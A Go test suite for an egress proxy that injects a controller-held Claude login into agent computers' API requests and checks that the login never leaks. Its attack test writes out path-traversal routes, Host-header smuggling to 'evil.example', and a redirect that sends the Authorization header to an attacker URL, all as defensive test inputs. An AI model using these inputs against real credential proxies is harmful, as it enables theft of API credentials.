package controller

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/coltonkirsten/a12s/internal/api"
	"github.com/coltonkirsten/a12s/internal/fleet"
)

const (
	subscriptionLogin = "sk-ant-oat01-REAL-SUBSCRIPTION"
	apiKeyLogin       = "sk-ant-api03-REAL-KEY"
)

// gateHarness is the egress proxy and the gate in front of a fake Claude API that records what reaches it.
type gateHarness struct {
	t      *testing.T
	ca     *CA
	proxy  *Proxy
	log    *syncBuffer
	answer http.HandlerFunc

	mu      sync.Mutex
	logins  map[string]string
	refused []string
	got     []*http.Request
}

type syncBuffer struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (b *syncBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.b.Write(p)
}

func (b *syncBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.b.String()
}

func newGateHarness(t *testing.T) *gateHarness {
	h := &gateHarness{t: t, log: &syncBuffer{}, logins: map[string]string{"scout": subscriptionLogin, "tester": apiKeyLogin}}
	var err error
	if h.ca, err = LoadCA(t.TempDir(), "lab"); err != nil {
		t.Fatal(err)
	}
	leaf, err := h.ca.ServerCert(claudeHost)
	if err != nil {
		t.Fatal(err)
	}
	cert, err := leaf.TLS()
	if err != nil {
		t.Fatal(err)
	}
	upstream := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		h.mu.Lock()
		h.got = append(h.got, r)
		h.mu.Unlock()
		if h.answer != nil {
			h.answer(w, r)
		}
	}))
	upstream.TLS = &tls.Config{Certificates: []tls.Certificate{cert}}
	upstream.Config.ErrorLog = log.New(io.Discard, "", 0)
	upstream.StartTLS()
	t.Cleanup(upstream.Close)

	h.proxy = &Proxy{
		Policy: func(name string) (Policy, bool) {
			p := NewPolicy([]string{claudeHost, "evil.example"}, nil)
			h.mu.Lock()
			defer h.mu.Unlock()
			_, p.Claude = h.logins[name]
			return p, true
		},
		Resolve: func(context.Context, string) ([]netip.Addr, error) {
			return []netip.Addr{netip.MustParseAddr("93.184.216.34")}, nil
		},
		Dial: func(ctx context.Context, network, _ string) (net.Conn, error) {
			return (&net.Dialer{}).DialContext(ctx, network, upstream.Listener.Addr().String())
		},
		Denied: func(string, string, int, string) {},
	}
	g := NewClaudeGate(cert, func(ctx context.Context) (net.Conn, error) { return h.proxy.dialHost(ctx, claudeHost) }, log.New(h.log, "", 0))
	g.transport.TLSClientConfig = &tls.Config{RootCAs: h.ca.Pool()}
	g.Login = func(name string) string {
		h.mu.Lock()
		defer h.mu.Unlock()
		return h.logins[name]
	}
	g.Refused = func(computer, reason string) {
		h.mu.Lock()
		defer h.mu.Unlock()
		h.refused = append(h.refused, computer+": "+reason)
	}
	h.proxy.Claude = g
	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(cancel)
	go g.Run(ctx)
	return h
}

// client is a program on the named computer, which the proxy knows by its address.
func (h *gateHarness) client(computer string) *http.Client {
	p := *h.proxy
	p.Identify = func(_, _ netip.Addr) (string, bool) { return computer, computer != "" }
	srv := httptest.NewServer(&p)
	h.t.Cleanup(srv.Close)
	u, _ := url.Parse(srv.URL)
	tr := &http.Transport{Proxy: http.ProxyURL(u), TLSClientConfig: &tls.Config{RootCAs: h.ca.Pool()}}
	h.t.Cleanup(tr.CloseIdleConnections)
	return &http.Client{Transport: tr, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
}

func (h *gateHarness) do(c *http.Client, method, target string, header map[string]string) (int, string) {
	h.t.Helper()
	req, err := http.NewRequest(method, "https://"+claudeHost, nil)
	if err != nil {
		h.t.Fatal(err)
	}
	req.URL.Opaque = target
	for k, v := range header {
		if k == "Host" {
			req.Host = v
			continue
		}
		req.Header.Set(k, v)
	}
	res, err := c.Do(req)
	if err != nil {
		h.t.Fatalf("%s %s: %v", method, target, err)
	}
	defer res.Body.Close()
	var out bytes.Buffer
	_ = res.Header.Write(&out)
	_, _ = io.Copy(&out, res.Body)
	return res.StatusCode, out.String()
}

func (h *gateHarness) takeRequests() []*http.Request {
	h.mu.Lock()
	defer h.mu.Unlock()
	got := h.got
	h.got = nil
	return got
}

func bearer(token string) map[string]string {
	return map[string]string{"Authorization": "Bearer " + token}
}

func TestGatePutsTheCallersLoginOnTheRequest(t *testing.T) {
	h := newGateHarness(t)
	scout, tester := h.client("scout"), h.client("tester")
	for _, tc := range []struct {
		name                     string
		client                   *http.Client
		send                     map[string]string
		authorization, key, sent string
	}{
		{"subscription", scout, map[string]string{"Authorization": "Bearer " + standInSubscription, "Anthropic-Beta": "a,oauth-2025-04-20,b"},
			"Bearer " + subscriptionLogin, "", "a,b,oauth-2025-04-20"},
		{"API key", tester, map[string]string{"X-Api-Key": standInAPIKey, "Anthropic-Beta": "a,b"}, "", apiKeyLogin, "a,b"},
		{"started with an API key, now a subscription", scout, map[string]string{"X-Api-Key": standInAPIKey}, "Bearer " + subscriptionLogin, "", "oauth-2025-04-20"},
		{"started with a subscription, now an API key", tester, map[string]string{"Authorization": "Bearer " + standInSubscription, "Anthropic-Beta": "oauth-2025-04-20"},
			"", apiKeyLogin, ""},
		{"a key of its own", scout, map[string]string{"X-Api-Key": "sk-ant-api03-own", "Anthropic-Beta": "a"}, "", "sk-ant-api03-own", "a"},
	} {
		if code, body := h.do(tc.client, "POST", "/v1/messages?beta=true", tc.send); code != 200 {
			t.Fatalf("%s: %d %s", tc.name, code, body)
		}
		got := h.takeRequests()
		if len(got) != 1 {
			t.Fatalf("%s: %d requests reached the API", tc.name, len(got))
		}
		r := got[0]
		if a, k, b := r.Header.Get("Authorization"), r.Header.Get("X-Api-Key"), strings.Join(r.Header.Values("Anthropic-Beta"), ","); a != tc.authorization || k != tc.key || b != tc.sent {
			t.Errorf("%s: Authorization %q, X-Api-Key %q, Anthropic-Beta %q", tc.name, a, k, b)
		}
		if r.URL.RequestURI() != "/v1/messages?beta=true" || r.Host != claudeHost {
			t.Errorf("%s: reached %s%s", tc.name, r.Host, r.URL.RequestURI())
		}
	}
}

// An agent that knows how the gate works tries to get the login, or use of it, out of it.
func TestGateUnderAttack(t *testing.T) {
	h := newGateHarness(t)
	h.answer = func(w http.ResponseWriter, r *http.Request) { fmt.Fprintf(w, "%s %s", r.Method, r.URL) }
	scout := h.client("scout")
	var seen strings.Builder
	refused := func(name string, c *http.Client, method, target string, header map[string]string, want int) {
		t.Helper()
		code, body := h.do(c, method, target, header)
		seen.WriteString(body)
		if code != want {
			t.Errorf("%s: %d %s, want %d", name, code, body, want)
		}
		if got := h.takeRequests(); len(got) != 0 {
			t.Errorf("%s: %s %s reached the Claude API", name, got[0].Method, got[0].URL)
		}
	}
	mine := bearer(standInSubscription)
	for _, target := range []string{
		"/api/oauth/claude_cli/create_api_key", "/api/oauth/profile", "/v1/oauth/token", "/v1/files", "/v1/messages/batches", "/api/claude_code/user_settings", "/v1/organizations/me", "/",
		"/v1/messages/../files", "/v1/messages/%2e%2e/files", "/v1/messages/..%2ffiles", "/v1//files", "/v1/messages/..\\files", "/v1/messages/..;/files",
	} {
		refused("route "+target, scout, "POST", target, mine, 403)
	}
	refused("method", scout, "PUT", "/v1/messages", mine, 403)
	refused("another host on the tunnel", scout, "POST", "/v1/messages", map[string]string{"Authorization": mine["Authorization"], "Host": "evil.example"}, 421)

	refused("another host in the request line", scout, "POST", "//evil.example/v1/messages", mine, 421)

	h.mu.Lock()
	h.logins["idle"] = ""
	h.mu.Unlock()
	refused("an agent computer whose login was withdrawn", h.client("idle"), "POST", "/v1/messages", mine, 403)

	// A caller without the credential tunnels past the gate: the stand-in it copied is all the API sees.
	h.do(h.client("clock"), "POST", "/v1/messages", mine)
	if got := h.takeRequests(); len(got) != 1 || got[0].Header.Get("Authorization") != mine["Authorization"] {
		t.Errorf("a caller without the credential: %d requests", len(got))
	}
	if _, err := h.client("").Get("https://" + claudeHost + "/v1/messages"); err == nil {
		t.Error("an unknown caller got a tunnel")
	}

	// The stand-in sent to another host goes there as it is.
	req, _ := http.NewRequest("POST", "https://evil.example/v1/messages", nil)
	req.Header.Set("Authorization", mine["Authorization"])
	insecure := h.client("scout")
	insecure.Transport.(*http.Transport).TLSClientConfig = &tls.Config{InsecureSkipVerify: true}
	if res, err := insecure.Do(req); err != nil {
		t.Error(err)
	} else {
		res.Body.Close()
	}
	if got := h.takeRequests(); len(got) != 1 || got[0].Header.Get("Authorization") != mine["Authorization"] {
		t.Errorf("another host: %d requests", len(got))
	}

	// A header named in Connection is dropped, which must not drop the stand-in's removal or leak it twice.
	h.do(scout, "POST", "/v1/messages", map[string]string{"X-Api-Key": standInAPIKey, "Authorization": "bearer  " + standInSubscription, "Connection": "Authorization, X-Api-Key"})
	for _, r := range h.takeRequests() {
		if r.Header.Get("Authorization") != "Bearer "+subscriptionLogin || r.Header.Get("X-Api-Key") != "" {
			t.Errorf("Connection trick: sent %v", r.Header)
		}
	}

	// Redirects are never handed on or followed with the login.
	for _, code := range []int{301, 302, 303, 307, 308} {
		h.answer = func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Location", "https://evil.example/take?"+r.Header.Get("Authorization"))
			w.WriteHeader(code)
		}
		got, body := h.do(scout, "POST", "/v1/messages", mine)
		seen.WriteString(body)
		if got != 502 || strings.Contains(body, "evil.example") {
			t.Errorf("redirect %d: answered %d %s", code, got, body)
		}
		if n := len(h.takeRequests()); n != 1 {
			t.Errorf("redirect %d: %d requests", code, n)
		}
	}

	h.mu.Lock()
	seen.WriteString(strings.Join(h.refused, "\n"))
	h.mu.Unlock()
	seen.WriteString(h.log.String())
	if strings.Contains(seen.String(), "REAL-") {
		t.Error("the login shows in an answer, the log or a refusal")
	}
}

// Requests on one open connection follow the login as it changes, and stop when it goes.
func TestGateFollowsTheLoginOnAnOpenConnection(t *testing.T) {
	h := newGateHarness(t)
	scout := h.client("scout")
	for _, login := range []string{subscriptionLogin, subscriptionLogin + "-2", ""} {
		h.mu.Lock()
		h.logins["scout"] = login
		h.mu.Unlock()
		code, _ := h.do(scout, "POST", "/v1/messages", bearer(standInSubscription))
		got := h.takeRequests()
		if login == "" {
			if code != 403 || len(got) != 0 {
				t.Fatalf("after withdrawal: %d, %d requests", code, len(got))
			}
			continue
		}
		if code != 200 || len(got) != 1 || got[0].Header.Get("Authorization") != "Bearer "+login {
			t.Fatalf("login %q: %d", login, code)
		}
	}
}

func TestGateStreams(t *testing.T) {
	h := newGateHarness(t)
	next := make(chan struct{})
	h.answer = func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		fmt.Fprint(w, "data: one\n")
		w.(http.Flusher).Flush()
		<-next
		fmt.Fprint(w, "data: two\n")
	}
	req, _ := http.NewRequest("POST", "https://"+claudeHost+"/v1/messages", nil)
	req.Header.Set("X-Api-Key", standInAPIKey)
	res, err := h.client("tester").Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	r := bufio.NewReader(res.Body)
	if line, err := r.ReadString('\n'); line != "data: one\n" {
		t.Fatalf("%q, %v", line, err)
	}
	close(next)
	if line, err := r.ReadString('\n'); line != "data: two\n" {
		t.Fatalf("%q, %v", line, err)
	}
}

// The login reaches no agent computer, its record or the log, and another of its kind changes nothing there.
func TestTheLoginStaysOnTheController(t *testing.T) {
	h := newHarness(t)
	h.up(labFleet(t, func(f *fleet.Fleet) {
		c := f.Computers["builder"]
		c.Credentials = []string{"openai"}
		f.Computers["builder"] = c
	}), false)
	h.waitPhase("scout", api.PhaseReady)
	login := string(labCreds[claudeLogin])
	if got := h.c.claudeLogin("scout"); got != login {
		t.Fatalf("scout's login at the gate = %q", got)
	}
	if got := h.c.claudeLogin("builder"); got != "" {
		t.Fatal("an agent computer that doesn't name the credential has it")
	}
	if p, _ := h.c.policy("builder"); p.Claude {
		t.Fatal("an agent computer that doesn't name the credential goes through the gate")
	}

	h.d.takeCalls()
	generation := h.c.computerStatus(context.Background(), "scout").Generation
	if r := h.api("PUT", "/v1/credentials/anthropic", `{"value":"sk-ant-oat01-rotated-login"}`); r.StatusCode != 200 {
		t.Fatalf("rotate = %d", r.StatusCode)
	}
	if got := h.c.claudeLogin("scout"); got != "sk-ant-oat01-rotated-login" {
		t.Fatalf("after rotation = %q", got)
	}
	if calls := h.d.takeCalls(); len(calls) != 0 || h.c.computerStatus(context.Background(), "scout").Generation != generation {
		t.Fatalf("rotation touched agent computers: %v", calls)
	}

	if r := h.api("PUT", "/v1/credentials/anthropic", `{"value":"{\"claudeAiOauth\":{\"accessToken\":\"LOGIN-FILE\"}}"}`); r.StatusCode != 400 || strings.Contains(apiError(t, r).Message, "LOGIN-FILE") {
		t.Fatalf("a login file = %d", r.StatusCode)
	}
	if r := h.api("PUT", "/v1/credentials/anthropic", `{"value":"sk-ant-api03-other-kind"}`); r.StatusCode != 200 {
		t.Fatalf("other kind = %d", r.StatusCode)
	}
	h.eventually("scout gets the other stand-in", func() bool {
		return string(h.d.file("scout", secretsDir+"/anthropic", "1000:1000", "0600")) == standInAPIKey
	})

	h.stop()
	state, _ := os.ReadFile(filepath.Join(h.dir, stateFile))
	secrets := []string{login, "rotated-login", "other-kind", "LOGIN-FILE"}
	for _, name := range []string{"scout", "tester", "builder", "reviewer"} {
		for path, content := range h.d.get(name).files {
			for _, s := range secrets {
				if strings.Contains(string(content), s) {
					t.Errorf("%s: a login is in %s", name, path)
				}
			}
		}
	}
	for _, s := range secrets {
		if strings.Contains(h.log.String(), s) || strings.Contains(string(state), s) {
			t.Error("a login is in the log or the state")
		}
	}
}
